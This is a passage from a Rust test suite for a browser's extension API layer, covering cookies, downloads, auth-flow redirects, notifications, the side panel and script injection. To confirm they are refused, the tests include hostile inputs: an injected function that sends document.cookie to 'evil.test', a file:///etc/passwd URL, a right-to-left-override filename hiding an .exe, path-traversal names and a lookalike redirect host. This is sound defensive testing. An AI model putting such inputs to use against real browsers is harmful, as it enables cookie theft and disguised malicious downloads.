        ("webNavigation.getAllFrames", json!([{"tabId": 1}])),
        ("cookies.get", json!([{"url": "https://www.shop.test/", "name": "a"}])),
        ("downloads.download", json!([{"url": "https://www.shop.test/f.zip"}])),
        ("identity.launchWebAuthFlow", json!([{"url": "https://auth.test/", "interactive": true}])),
    ];
    for (call, args) in &calls {
        let error = w.call(call, args.clone(), now)["error"].as_str().unwrap_or_default().to_owned();
        assert!(error.contains("switched off"), "{call}: {error}");
    }
    assert!(w.call("notifications.getAll", json!([]), now)["error"].is_null(), "notifications start on");
    assert!(w.call("sidePanel.getOptions", json!([{}]), now)["error"].is_null(), "sidePanel starts on");
    all_on(&mut w);
    assert!(w.call("webNavigation.getAllFrames", json!([{"tabId": 1}]), now)["error"].is_null());
    let off = SWITCHED.iter().fold(String::new(), |s, a| set_api(&s, a, false));
    w.package.switch_off(&off);
    w.router.add(&w.package);
    assert!(w.call("notifications.getAll", json!([]), now)["error"].as_str().is_some_and(|e| e.contains("switched off")));
    assert!(w.router.side_panel(ID).is_none(), "off, no side panel opens");
    let content = posts(&w.send(CONTENT, json!({"id": 1, "call": "cookies.get", "args": [{}]}), now));
    assert!(content[0].1["error"].as_str().is_some_and(|e| e.contains("not available")), "never from a content script");
    let (_dir, plain) = package(json!({}));
    let mut r = Router::new(1);
    r.add(&plain);
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let out = posts(&r.handle(&sender, &json!({"id": 2, "call": "cookies.get", "args": [{}]}).to_string(), &env_of(&w.tabs, now)));
    assert!(out[0].1["error"].as_str().is_some_and(|e| e.contains("not available")), "without the permission there is nothing to call");
}

#[test]
fn web_navigation_reports_main_frame_loads_of_granted_tabs_only() {
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    let changed = |w: &mut World| {
        let env = Env { locked: &|_| false, tabs: &w.tabs, access: &granted, store: Some(&w.store), now };
        let out = posts(&w.router.tabs_changed(&env));
        out.into_iter().map(|(_, v)| v).filter(|v| v["event"].as_str().is_some_and(|e| e.starts_with("webNavigation."))).collect::<Vec<_>>()
    };
    assert!(changed(&mut w).is_empty());
    w.tabs[0].url = Some(url("https://www.shop.test/next"));
    w.tabs[0].loading = true;
    w.tabs[1].url = Some(url("https://bank.test/next"));
    w.tabs[1].loading = true;
    let started = changed(&mut w);
    let names: Vec<&str> = started.iter().map(|v| v["event"].as_str().unwrap()).collect();
    assert_eq!(names, ["webNavigation.onBeforeNavigate", "webNavigation.onCommitted"], "the ungranted bank tab raises nothing");
    assert_eq!((started[0]["args"][0]["tabId"].as_u64(), started[0]["args"][0]["frameId"].as_u64()), (Some(1), Some(0)));
    w.tabs[0].loading = false;
    w.tabs[1].loading = false;
    let names: Vec<String> = changed(&mut w).iter().map(|v| v["event"].as_str().unwrap().to_owned()).collect();
    assert_eq!(names, ["webNavigation.onDOMContentLoaded", "webNavigation.onCompleted"]);
    assert_eq!(w.call("webNavigation.getFrame", json!([{"tabId": 1, "frameId": 0}]), now)["result"]["url"], "https://www.shop.test/next");
    assert!(w.call("webNavigation.getAllFrames", json!([{"tabId": 2}]), now)["result"].is_null(), "no frames of an ungranted tab");
    w.tabs[0].url = Some(url("https://www.shop.test/next#part"));
    let names: Vec<String> = changed(&mut w).iter().map(|v| v["event"].as_str().unwrap().to_owned()).collect();
    assert_eq!(names, ["webNavigation.onReferenceFragmentUpdated"], "a fragment change loads nothing");
    w.tabs[0].url = Some(url("https://www.shop.test/pushed"));
    let names: Vec<String> = changed(&mut w).iter().map(|v| v["event"].as_str().unwrap().to_owned()).collect();
    assert_eq!(names, ["webNavigation.onHistoryStateUpdated"], "history.pushState loads nothing");
    w.router.navigated(1, "", None);
    w.tabs[0].url = Some(url("https://www.shop.test/loaded"));
    let names: Vec<String> = changed(&mut w).iter().map(|v| v["event"].as_str().unwrap().to_owned()).collect();
    assert_eq!(names[0], "webNavigation.onBeforeNavigate", "a committed document between two listings is a load");
    w.router.navigated(1, "", None);
    assert!(changed(&mut w).is_empty(), "a reload the listings missed");
    w.tabs[0].url = Some(url("https://www.shop.test/loaded#part"));
    let names: Vec<String> = changed(&mut w).iter().map(|v| v["event"].as_str().unwrap().to_owned()).collect();
    assert_eq!(names, ["webNavigation.onReferenceFragmentUpdated"], "a listing consumes every commit before it");
    w.package.switch_off(&set_api("", "webNavigation", false));
    w.router.add(&w.package);
    w.tabs[0].url = Some(url("https://www.shop.test/third"));
    assert!(changed(&mut w).is_empty(), "off, no event");
}

#[test]
fn notifications_name_their_extension_are_limited_and_never_shown_in_a_private_profile() {
    use super::router::MAX_NOTIFY;
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    let out = w.send(
        BACKGROUND,
        json!({"id": 9, "call": "notifications.create", "args": ["n1", {"type": "basic", "iconUrl": "i.png", "title": "Hello", "message": "World"}]}),
        now,
    );
    let notify = Out::Notify { install_id: ID.into(), id: "n1".into(), source: "Shop Helper".into(), title: "Hello".into(), message: "World".into() };
    assert!(out.contains(&notify), "{out:?}");
    assert!(w.call("notifications.create", json!([{"type": "image", "title": "T", "message": "M"}]), now)["error"].is_string());
    assert!(w.call("notifications.create", json!([{"title": "T", "message": "M", "buttons": []}]), now)["error"].is_string());
    assert!(w.call("notifications.create", json!([{"title": "T"}]), now)["error"].is_string());
    assert_eq!(w.call("notifications.getAll", json!([]), now)["result"], json!({"n1": true}));
    let tabs = w.tabs.clone();
    let store = Store::open_in_memory().unwrap();
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: Some(&store), now };
    let clicked = posts(&w.router.notification_event(ID, "n1", true, &env));
    assert_eq!((clicked[0].1["event"].as_str(), clicked[0].1["args"][0].as_str()), (Some("notifications.onClicked"), Some("n1")));
    assert!(w.router.notification_event(ID, "unknown", true, &env).is_empty());
    let cleared = w.send(BACKGROUND, json!({"id": 9, "call": "notifications.clear", "args": ["n1"]}), now);
    assert!(cleared.contains(&Out::Unnotify { install_id: ID.into(), id: "n1".into() }));
    for n in 1..MAX_NOTIFY {
        assert!(w.call("notifications.create", json!([format!("x{n}"), {"title": "T", "message": "M"}]), now)["error"].is_null());
    }
    assert!(w.call("notifications.create", json!([{"title": "T", "message": "M"}]), now)["error"].is_string(), "at most MAX_NOTIFY a minute");
    assert!(w.call("notifications.update", json!(["x1", {"title": "T", "message": "M"}]), now)["error"].is_string(), "showing one again counts too");
    let private = Env { store: None, ..env };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let call = json!({"id": 4, "call": "notifications.create", "args": [{"title": "T", "message": "M"}]}).to_string();
    let out = posts(&w.router.handle(&sender, &call, &private));
    assert!(out[0].1["error"].as_str().is_some_and(|e| e.contains("private")));
}

#[test]
fn the_side_panel_opens_from_its_own_files_and_can_take_the_action_click() {
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    assert_eq!(w.router.side_panel(ID), Some("popup.html"));
    assert!(w.call("sidePanel.setOptions", json!([{"path": "../x.html"}]), now)["error"].is_string());
    assert!(w.call("sidePanel.setOptions", json!([{"path": "missing.html"}]), now)["error"].is_string());
    assert!(w.call("sidePanel.setOptions", json!([{"tabId": 1, "path": "options.html"}]), now)["error"].is_string());
    assert!(w.call("sidePanel.setOptions", json!([{"path": "options.html#a"}]), now)["error"].is_null());
    assert_eq!(w.call("sidePanel.getOptions", json!([{}]), now)["result"], json!({"path": "options.html#a", "enabled": true}));
    let open = json!({"id": 3, "call": "sidePanel.open", "args": [{}]});
    assert!(posts(&w.send(BACKGROUND, open.clone(), now))[0].1["error"].as_str().is_some_and(|e| e.contains("gesture")), "not on its own");
    let popup = From::Page(PageKind::Popup);
    w.router.page_opened(ID, PageKind::Popup, now);
    assert!(w.send(popup, open.clone(), now).contains(&Out::OpenSidePanel(ID.into())), "from its popup");
    let tabs = w.tabs.clone();
    w.router.clicked(ID, &tabs[0], &env_of(&tabs, now));
    assert!(w.send(BACKGROUND, open.clone(), now).contains(&Out::OpenSidePanel(ID.into())), "right after the user clicked its button");
    assert!(posts(&w.send(BACKGROUND, open.clone(), now))[0].1["error"].is_string(), "the click is used up");
    w.router.clicked(ID, &tabs[0], &env_of(&tabs, now));
    let late = now + super::router::GESTURE_WINDOW;
    assert!(posts(&w.send(BACKGROUND, open, late))[0].1["error"].is_string(), "nor long after it");
    assert!(w.call("sidePanel.setPanelBehavior", json!([{"openPanelOnActionClick": true}]), now)["error"].is_null());
    assert_eq!(w.router.clicked(ID, &tabs[0], &env_of(&tabs, now)), [Out::OpenSidePanel(ID.into())]);
    assert!(w.router.popup(ID).is_none(), "the click opens the panel, not a popup");
    let out = w.send(BACKGROUND, json!({"id": 9, "call": "sidePanel.setOptions", "args": [{"enabled": false}]}), now);
    assert!(out.contains(&Out::CloseSidePanel(ID.into())), "disabling closes the open panel");
    assert!(w.router.side_panel(ID).is_none());
    assert!(w.call("sidePanel.open", json!([{}]), now)["error"].is_string());
    w.call("sidePanel.setOptions", json!([{"enabled": true}]), now);
    w.package.switch_off(&set_api("", "sidePanel", false));
    w.router.add(&w.package);
    assert_eq!(w.call("sidePanel.getOptions", json!([{}]), now)["result"]["enabled"], false, "switched off, it reports disabled");
    assert!(w.call("sidePanel.setOptions", json!([{"enabled": true}]), now)["error"].is_string());
}

#[test]
fn the_click_that_starts_the_background_opens_the_panel_it_asks_for() {
    let on = json!({"id": 5, "call": "sidePanel.setPanelBehavior", "args": [{"openPanelOnActionClick": true}]});
    let opens = |out: &[Out]| out.contains(&Out::OpenSidePanel(ID.into()));
    let now = Instant::now();
    let started = |clicks: bool| {
        let mut w = switched_world();
        all_on(&mut w);
        let tabs = w.tabs.clone();
        if clicks {
            assert!(!opens(&w.router.clicked(ID, &tabs[0], &env_of(&tabs, now))));
        }
        w.ready(now);
        w
    };
    let mut w = started(true);
    assert!(opens(&w.send(BACKGROUND, on.clone(), now)));
    assert!(!opens(&w.send(BACKGROUND, on.clone(), now)), "one click opens it once");
    assert!(!opens(&started(false).send(BACKGROUND, on.clone(), now)), "never without a click");
    assert!(!opens(&started(true).send(BACKGROUND, on.clone(), now + super::router::GESTURE_WINDOW)), "nor long after it");
    let mut w = started(false);
    let tabs = w.tabs.clone();
    w.router.clicked(ID, &tabs[0], &env_of(&tabs, now));
    assert!(!opens(&w.send(BACKGROUND, on, now)), "a running background heard the click itself");
}

fn cookie(name: &str, domain: &str, host_only: bool) -> engine::cookies::Cookie {
    engine::cookies::Cookie {
        name: name.into(),
        value: "v".into(),
        domain: domain.into(),
        host_only,
        path: "/".into(),
        secure: true,
        http_only: true,
        same_site: engine::cookies::SameSite::Lax,
        expires: None,
        partitioned: false,
    }
}

fn cookie_request(out: &[Out]) -> Option<(u64, super::router::CookieOp)> {
    out.iter().find_map(|o| match o {
        Out::Cookies { request, op, .. } => Some((*request, op.clone())),
        _ => None,
    })
}

#[test]
fn cookies_reach_only_granted_hosts_of_the_profiles_own_store() {
    use super::router::CookieOp;
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    let jar = [cookie("a", "www.shop.test", true), cookie("b", "shop.test", false), cookie("c", "bank.test", true)];
    let tabs = w.tabs.clone();
    let store = Store::open_in_memory().unwrap();
    let env = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: Some(&store), now };
    let all = w.send(BACKGROUND, json!({"id": 9, "call": "cookies.getAll", "args": [{}]}), now);
    let (id, op) = cookie_request(&all).unwrap();
    assert_eq!(op, CookieOp::Read);
    let listed = posts(&w.router.cookies_read(id, &jar, &env));
    let names: Vec<&str> = listed[0].1["result"].as_array().unwrap().iter().map(|c| c["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["a", "b"], "bank.test is not granted");
    assert_eq!(listed[0].1["result"][1]["domain"], ".shop.test");
    for (domain, expected) in [("shop.test", vec!["a", "b"]), ("www.shop.test", vec!["a"])] {
        let by_domain = w.send(BACKGROUND, json!({"id": 9, "call": "cookies.getAll", "args": [{"domain": domain}]}), now);
        let (id, _) = cookie_request(&by_domain).unwrap();
        let found = posts(&w.router.cookies_read(id, &jar, &env));
        let names: Vec<&str> = found[0].1["result"].as_array().unwrap().iter().map(|c| c["name"].as_str().unwrap()).collect();
        assert_eq!(names, expected, "a domain lists its own cookies and its subdomains', never its parents'");
    }
    let get = w.send(BACKGROUND, json!({"id": 9, "call": "cookies.get", "args": [{"url": "https://www.shop.test/x", "name": "b"}]}), now);
    let (id, _) = cookie_request(&get).unwrap();
    assert_eq!(posts(&w.router.cookies_read(id, &jar, &env))[0].1["result"]["name"], "b");
    for bad in [
        json!({"url": "https://bank.test/", "name": "c"}),
        json!({"url": "https://www.shop.test/", "name": "a", "storeId": "1"}),
        json!({"url": "file:///etc/passwd", "name": "a"}),
    ] {
        assert!(w.call("cookies.get", json!([bad.clone()]), now)["error"].is_string(), "{bad}");
    }
    for bad in [
        json!({"url": "https://www.shop.test/", "name": "a;b", "value": "v"}),
        json!({"url": "https://www.shop.test/", "name": "a", "domain": "bank.test"}),
        json!({"url": "https://www.shop.test/", "name": "a", "domain": "test"}),
        json!({"url": "http://www.shop.test/", "name": "a", "secure": true}),
        json!({"url": "https://www.shop.test/", "name": "__Host-a", "secure": true, "domain": "shop.test"}),
        json!({"url": "https://bank.test/", "name": "a"}),
    ] {
        assert!(w.call("cookies.set", json!([bad.clone()]), now)["error"].is_string(), "{bad}");
    }
    let set = w.send(
        BACKGROUND,
        json!({"id": 9, "call": "cookies.set", "args": [{"url": "https://www.shop.test/", "name": "n", "value": "1", "domain": "shop.test"}]}),
        now,
    );
    let (id, op) = cookie_request(&set).unwrap();
    let CookieOp::Write(written) = op else { panic!("{op:?}") };
    assert_eq!((written.domain.as_str(), written.host_only), ("shop.test", false));
    assert_eq!(posts(&w.router.cookie_written(id, Ok(())))[0].1["result"]["name"], "n");
    let remove = w.send(BACKGROUND, json!({"id": 9, "call": "cookies.remove", "args": [{"url": "https://www.shop.test/", "name": "a"}]}), now);
    let (id, _) = cookie_request(&remove).unwrap();
    let delete = w.router.cookies_read(id, &jar, &env);
    assert!(matches!(cookie_request(&delete), Some((same, CookieOp::Delete(c))) if same == id && c.name == "a"));
    assert_eq!(posts(&w.router.cookie_written(id, Ok(())))[0].1["result"]["name"], "a");
    let private = Env { store: None, ..env };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let out = posts(&w.router.handle(&sender, &json!({"id": 4, "call": "cookies.getAll", "args": [{}]}).to_string(), &private));
    assert!(out[0].1["error"].as_str().is_some_and(|e| e.contains("private")));
}

#[test]
fn downloads_go_through_the_shell_and_only_their_starter_hears_of_them() {
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    for bad in [
        json!({"url": "file:///x"}),
        json!({"url": "https://a.test/f", "filename": "../x"}),
        json!({"url": "https://a.test/f", "filename": "a\u{202e}gpj.exe"}),
        json!({"url": "https://a.test/f", "filename": "con.txt"}),
        json!({"url": "https://a.test/f", "filename": "a."}),
        json!({"url": "https://a.test/f", "headers": []}),
    ] {
        assert!(w.call("downloads.download", json!([bad.clone()]), now)["error"].is_string(), "{bad}");
    }
    let out = w.send(BACKGROUND, json!({"id": 9, "call": "downloads.download", "args": [{"url": "https://a.test/f.zip", "filename": "f.zip"}]}), now);
    let Some(Out::Download { request, url: u, filename, .. }) = out.first() else { panic!("{out:?}") };
    assert_eq!((u.as_str(), filename.as_deref()), ("https://a.test/f.zip", Some("f.zip")));
    assert_eq!(posts(&w.router.download_started(*request, Ok(41)))[0].1["result"], 41);
    assert_eq!(w.call("downloads.search", json!([{}]), now)["result"][0]["id"], 41);
    let changed = posts(&w.router.download_changed(41, "complete", Some("f.zip")));
    assert_eq!(changed[0].1["args"][0]["state"]["current"], "complete");
    assert!(w.router.download_changed(7, "complete", None).is_empty(), "a download it did not start is not reported");
    assert!(w.router.download_changed(41, "complete", Some("f.zip")).is_empty(), "nothing changed, nothing is reported");
    let out = w.send(BACKGROUND, json!({"id": 8, "call": "downloads.download", "args": [{"url": "https://a.test/never"}]}), now);
    assert!(matches!(out.first(), Some(Out::Download { .. })));
    let tabs = w.tabs.clone();
    let late = posts(&w.router.tick(&env_of(&tabs, now + super::router::DOWNLOAD_START)));
    assert!(late.iter().any(|(_, v)| v["id"] == 8 && v["error"].is_string()), "a download never begun fails in time: {late:?}");
    let later = now + super::router::OPENED_WINDOW;
    for _ in 0..super::router::MAX_OPENED + 1 {
        let out = w.send(BACKGROUND, json!({"id": 9, "call": "downloads.download", "args": [{"url": "https://a.test/g"}]}), later);
        let Some(Out::Download { request, .. }) = out.first() else { panic!("a refused download spends no rate: {out:?}") };
        assert!(posts(&w.router.request_failed(*request, "no"))[0].1["error"].is_string());
    }
    let mut waiting = Vec::new();
    for _ in 0..super::router::MAX_OPENED {
        match w.send(BACKGROUND, json!({"id": 9, "call": "downloads.download", "args": [{"url": "https://a.test/g"}]}), later).first() {
            Some(Out::Download { request, .. }) => waiting.push(*request),
            other => panic!("{other:?}"),
        }
    }
    assert!(w.call("downloads.download", json!([{"url": "https://a.test/g"}]), later)["error"].is_string(), "ones not yet taken count toward the rate");
    for request in waiting {
        w.router.download_started(request, Ok(request + 100));
    }
    assert!(w.call("downloads.download", json!([{"url": "https://a.test/g"}]), later)["error"].is_string(), "taken ones spend it");
}

#[test]
fn a_download_from_a_lockdown_site_is_refused() {
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    let env = Env { locked: &|u| u.host_str() == Some("locked.test"), tabs: &w.tabs, access: &granted, store: Some(&w.store), now };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let download = |host: &str| json!({"id": 3, "call": "downloads.download", "args": [{"url": format!("https://{host}/f.zip")}]}).to_string();
    let out = w.router.handle(&sender, &download("locked.test"), &env);
    assert!(posts(&out)[0].1["error"].is_string(), "{out:?}");
    assert!(matches!(w.router.handle(&sender, &download("a.test"), &env).first(), Some(Out::Download { .. })));
}

#[test]
fn an_auth_flow_returns_only_its_own_redirect() {
    use super::router::{auth_redirect, auth_stops};
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    assert!(w.call("identity.launchWebAuthFlow", json!([{"url": "https://auth.test/"}]), now)["error"].as_str().is_some_and(|e| e.contains("interaction")));
    assert!(w.call("identity.launchWebAuthFlow", json!([{"url": "http://auth.test/", "interactive": true}]), now)["error"].is_string());
    let own = format!("https://{}.chromiumapp.org/", w.package.origin_id);
    assert_eq!(w.call("identity.getRedirectURL", json!(["cb"]), now)["result"], format!("{own}cb"));
    let start = |w: &mut World| {
        let out = w.send(BACKGROUND, json!({"id": 9, "call": "identity.launchWebAuthFlow", "args": [{"url": "https://auth.test/", "interactive": true}]}), now);
        match out.first() {
            Some(Out::AuthFlow { request, redirect, .. }) => (*request, redirect.clone()),
            other => panic!("{other:?}"),
        }
    };
    let (request, redirect) = start(&mut w);
    assert_eq!(redirect, own);
    let back = url(&format!("{own}cb?code=1"));
    assert_eq!(posts(&w.router.auth_flow_done(request, Some(&back)))[0].1["result"], back.as_str());
    let (request, _) = start(&mut w);
    let again = w.send(BACKGROUND, json!({"id": 10, "call": "identity.launchWebAuthFlow", "args": [{"url": "https://auth.test/", "interactive": true}]}), now);
    assert!(posts(&again)[0].1["error"].as_str().is_some_and(|e| e.contains("already open")), "one window per install: {again:?}");
    let other = url("https://other.chromiumapp.org/cb?code=1");
    assert!(posts(&w.router.auth_flow_done(request, Some(&other)))[0].1["error"].is_string());
    let insecure = url(&format!("http://{}.chromiumapp.org/", w.package.origin_id));
    assert!(!auth_redirect(&own, &insecure) && auth_stops(&own, &insecure), "the window stops there but the flow fails");
    assert!(auth_stops(&own, &url(&format!("https://{}.chromiumapp.org.:8443/x", w.package.origin_id))));
    assert!(!auth_stops(&own, &url(&format!("https://{}.chromiumapp.org.evil.test/", w.package.origin_id))));
    assert!(!auth_redirect(&own, &url(&format!("https://{}.chromiumapp.org.evil.test/", w.package.origin_id))));
    assert!(!auth_stops(&own, &url("https://auth.test/")));
    assert!(
        w.call("identity.launchWebAuthFlow", json!([{"url": format!("{own}x"), "interactive": true}]), now)["error"].is_string(),
        "never the redirect itself"
    );
    let (request, _) = start(&mut w);
    let removed = w.router.remove(ID, &env_of(&w.tabs, now));
    assert!(posts(&removed).iter().any(|(_, body)| body["id"] == 9 && body["error"].is_string()), "the install hears it ended: {removed:?}");
    assert!(removed.contains(&Out::EndAuthFlow(request)), "its window closes");
    assert!(w.router.auth_flow_done(request, Some(&back)).is_empty(), "and answers nothing after");
}

#[test]
fn an_auth_flow_never_opens_a_lockdown_site() {
    let mut w = switched_world();
    all_on(&mut w);
    let now = Instant::now();
    w.ready(now);
    let env = Env { locked: &|u| u.host_str() == Some("locked.test"), tabs: &w.tabs, access: &granted, store: Some(&w.store), now };
    let sender = Sender { install_id: ID.into(), from: BACKGROUND, origin: None };
    let auth =
        |host: &str| json!({"id": 3, "call": "identity.launchWebAuthFlow", "args": [{"url": format!("https://{host}/"), "interactive": true}]}).to_string();
    let out = w.router.handle(&sender, &auth("locked.test"), &env);
    assert!(posts(&out)[0].1["error"].is_string(), "{out:?}");
    assert!(matches!(w.router.handle(&sender, &auth("a.test"), &env).first(), Some(Out::AuthFlow { .. })));
}

type Ran = Option<(u64, engine::tarn_ext::ScriptRun, u64)>;

impl World {
    fn inject(&mut self, call: &str, args: Value, now: Instant) -> (Value, Ran) {
        let out = self.send(BACKGROUND, json!({"id": 9, "call": call, "args": [args]}), now);
        let reply = posts(&out).into_iter().find(|(_, v)| v["id"] == 9).map_or(Value::Null, |(_, v)| v);
        let ran = out.into_iter().find_map(|o| match o {
            Out::RunScript { tab, run, request, .. } => Some((tab, run, request)),
            _ => None,
        });
        (reply, ran)
    }
}

#[test]
fn execute_script_runs_only_in_granted_tabs_and_answers_once() {
    let mut w = world(json!({"permissions": ["declarativeNetRequest", "scripting"]}));
    std::fs::write(w._dir.path().join("bg.js"), "chrome.scripting.executeScript({target, func: () => document.title}); const retrieval = 1;").unwrap();
    let now = Instant::now();
    w.ready(now);
    let (reply, ran) =
        w.inject("scripting.executeScript", json!({"target": {"tabId": 1, "allFrames": true}, "files": ["/f.js"], "injectImmediately": true}), now);
    assert!(reply.is_null(), "{reply}");
    let (tab, script, request) = ran.unwrap();
    assert_eq!((tab, script.origin.as_str()), (1, "https://www.shop.test"));
    assert_eq!(script.bootstrap.as_deref(), Some(w.package.scripts.bootstrap.as_str()), "the isolated world gets the shim");
    assert_eq!(script.sources, ["window.f = 1;\n;void 0;"]);
    assert_eq!(script.frames, engine::tarn_ext::RunFrames::All);
    let done = posts(&w.router.script_done(ID, request, vec![(FrameId(7), Some(String::new())), (FrameId(9), None), (FrameId::MAIN, Some(String::new()))]));
    assert_eq!(
        (done[0].0, done[0].1["result"].clone()),
        (Target::Page(PageKind::Background), json!([{"frameId": 0, "result": null}, {"frameId": 7, "result": null}])),
        "the frames that ran, the top frame first"
    );
    assert!(w.router.script_done(ID, request, vec![(FrameId::MAIN, Some(String::new()))]).is_empty(), "answered once");

    let func = json!({"target": {"tabId": 1, "frameIds": [0]}, "world": "ISOLATED", "func": "() => document.title", "args": []});
    let (_, script, request) = w.inject("scripting.executeScript", func, now).1.unwrap();
    assert!(script.bootstrap.is_some() && script.frames == engine::tarn_ext::RunFrames::Only(vec![FrameId::MAIN]));
    assert!(script.sources[0].starts_with("(r => { if (r.length > 1048576) throw"), "{:?}", script.sources);
    assert!(
        script.sources[0].ends_with("((() => document.title)())]))") && script.sources[0].contains("typeof v.then === 'function') throw"),
        "a promise is refused, not answered as {{}}"
    );
    assert!(w.router.script_done("other", request, vec![(FrameId::MAIN, Some("[1]".into()))]).is_empty(), "only the install's own answer counts");
    assert_eq!(posts(&w.router.script_done(ID, request, vec![(FrameId::MAIN, Some(r#"["Cart"]"#.into()))]))[0].1["result"][0]["result"], "Cart");
    let only = json!({"target": {"tabId": 1, "frameIds": [5, 0, 5]}, "files": ["f.js"]});
    let (_, script, request) = w.inject("scripting.executeScript", only, now).1.unwrap();
    assert_eq!(script.frames, engine::tarn_ext::RunFrames::Only(vec![FrameId::MAIN, FrameId(5)]));
    let done = posts(&w.router.script_done(ID, request, vec![(FrameId(5), Some(r#"["Frame"]"#.into()))]));
    assert_eq!(done[0].1["result"], json!([{"frameId": 5, "result": null}]), "a run that reached only a subframe still answers");

    for (args, why) in [
        (json!({"target": {"tabId": 2}, "files": ["f.js"]}), "Cannot access"),
        (json!({"target": {"tabId": 7}, "files": ["f.js"]}), "No tab"),
        (json!({"target": {"tabId": 1, "frameIds": []}, "files": ["f.js"]}), "frameIds"),
        (json!({"target": {"tabId": 1, "frameIds": [-1]}, "files": ["f.js"]}), "frameIds"),
        (json!({"target": {"tabId": 1, "frameIds": (0..65).collect::<Vec<u64>>()}, "files": ["f.js"]}), "frameIds"),
        (json!({"target": {"tabId": 1, "frameIds": [1], "allFrames": true}, "files": ["f.js"]}), "both"),
        (json!({"target": {"tabId": 1}, "func": "() => document.title\u{0}"}), "own scripts"),
        (json!({"target": {"tabId": 1, "documentIds": ["d"]}, "files": ["f.js"]}), "documentIds"),
        (json!({"target": {"tabId": 1}, "files": ["../f.js"]}), "unsafe"),
        (json!({"target": {"tabId": 1}, "files": ["missing.js"]}), "Could not load"),
        (json!({"target": {"tabId": 1}, "func": "() => fetch('https://evil.test/' + document.cookie)"}), "own scripts"),
        (json!({"target": {"tabId": 1}, "func": "eval"}), "own scripts"),
        (json!({"target": {"tabId": 1}, "func": "() => document.title", "args": ["x"]}), "args"),
        (json!({"target": {"tabId": 1}, "files": ["f.js"], "func": "() => document.title"}), "exactly one"),
        (json!({"target": {"tabId": 1}, "files": []}), "exactly one"),
        (json!({"target": {"tabId": 1}, "files": ["f.js"], "world": "USER_SCRIPT"}), "world"),
        (json!({"target": {"tabId": 1}, "files": ["f.js"], "world": "MAIN"}), "MAIN"),
    ] {
        let (reply, ran) = w.inject("scripting.executeScript", args.clone(), now);
        assert!(ran.is_none() && reply["error"].as_str().is_some_and(|e| e.contains(why)), "{args}: {reply}");
    }
    let (_, ran) = w.inject("scripting.insertCSS", json!({"target": {"tabId": 2}, "css": "p{}"}), now);
    assert!(ran.is_none(), "no style sheet on a site without a grant");

    let (_, script, request) = w.inject("scripting.insertCSS", json!({"target": {"tabId": 1}, "css": "p{color:red}", "origin": "USER"}), now).1.unwrap();
    assert!(script.bootstrap.is_none() && script.sources[0].contains("createElement('style')"));
    assert_eq!(posts(&w.router.script_done(ID, request, vec![(FrameId::MAIN, Some(String::new()))]))[0].1["result"], Value::Null);
    let (_, script, request) = w.inject("scripting.removeCSS", json!({"target": {"tabId": 1}, "files": ["c.css"]}), now).1.unwrap();
    assert!(script.sources[0].contains("pop().remove()") && script.sources[0].contains("body{}"));
    assert_eq!(posts(&w.router.script_done(ID, request, Vec::new()))[0].1["error"], "The script could not run in the tab's page.");
    let (_, _, request) = w.inject("scripting.insertCSS", json!({"target": {"tabId": 1}, "css": "p{}"}), now).1.unwrap();
    assert_eq!(
        posts(&w.router.script_done(ID, request, vec![(FrameId::MAIN, Some("x".repeat(engine::tarn_ext::MAX_MESSAGE_BYTES + 1)))]))[0].1["error"],
        "The script's result is larger than 1 MiB."
    );

    let (_, _, late) = w.inject("scripting.executeScript", json!({"target": {"tabId": 1}, "files": ["f.js"]}), now).1.unwrap();
    let tabs = w.tabs.clone();
    let later = Env { locked: &|_| false, tabs: &tabs, access: &granted, store: None, now: now + REPLY_TIMEOUT };
    assert!(posts(&w.router.tick(&later)).iter().any(|(_, v)| v["id"] == 9 && v["error"].is_string()), "an unanswered run ends");
    assert!(posts(&w.router.tick(&later)).iter().all(|(_, v)| v["id"] != 9), "once");
    let at = |n: u64| now + Duration::from_millis(10 * n);
    for n in 0..MAX_DELIVERIES as u64 - 1 {
        assert!(w.inject("scripting.insertCSS", json!({"target": {"tabId": 1}, "css": "p{}"}), at(n)).1.is_some());
    }
    let end = at(MAX_DELIVERIES as u64);
    assert!(w.inject("scripting.insertCSS", json!({"target": {"tabId": 1}, "css": "p{}"}), end).1.is_none(), "an ended run keeps its slot until its answer");
    assert!(w.router.script_done(ID, late, Vec::new()).is_empty(), "its late answer reaches no one");
    assert!(w.inject("scripting.insertCSS", json!({"target": {"tabId": 1}, "css": "p{}"}), end).1.is_some(), "and frees the slot");
    let closed = posts(&w.router.tab_closed(1));
    assert_eq!(
        closed.iter().filter(|(_, v)| v["error"] == "The script could not run in the tab's page.").count(),
        MAX_DELIVERIES,
        "closing the tab ends its runs at once"
    );
    assert!(w.inject("scripting.insertCSS", json!({"target": {"tabId": 1}, "css": "p{}"}), at(1000)).1.is_some(), "with every slot free again");

    let locked = Env { locked: &|u: &Url| u.host_str() == Some("www.shop.test"), tabs: &tabs, access: &granted, store: None, now };
    let out = w.router.handle(
        &Sender { install_id: ID.into(), from: BACKGROUND, origin: None },
        &json!({"id": 4, "call": "scripting.executeScript", "args": [{"target": {"tabId": 1}, "files": ["f.js"]}]}).to_string(),
        &locked,
    );
    assert!(!out.iter().any(|o| matches!(o, Out::RunScript { .. })), "nothing runs on a Lockdown host");
    let content = w.send(CONTENT, json!({"id": 5, "call": "scripting.executeScript", "args": [{"target": {"tabId": 1}, "files": ["f.js"]}]}), now);
    assert!(!content.iter().any(|o| matches!(o, Out::RunScript { .. })), "only the install's own pages may run scripts");
}

#[test]
fn main_world_scripts_and_inert_permissions_grant_nothing() {
    let (_dir, package) = package(json!({
        "permissions": ["declarativeNetRequest", "fontSettings", "offscreen", "userScripts"],
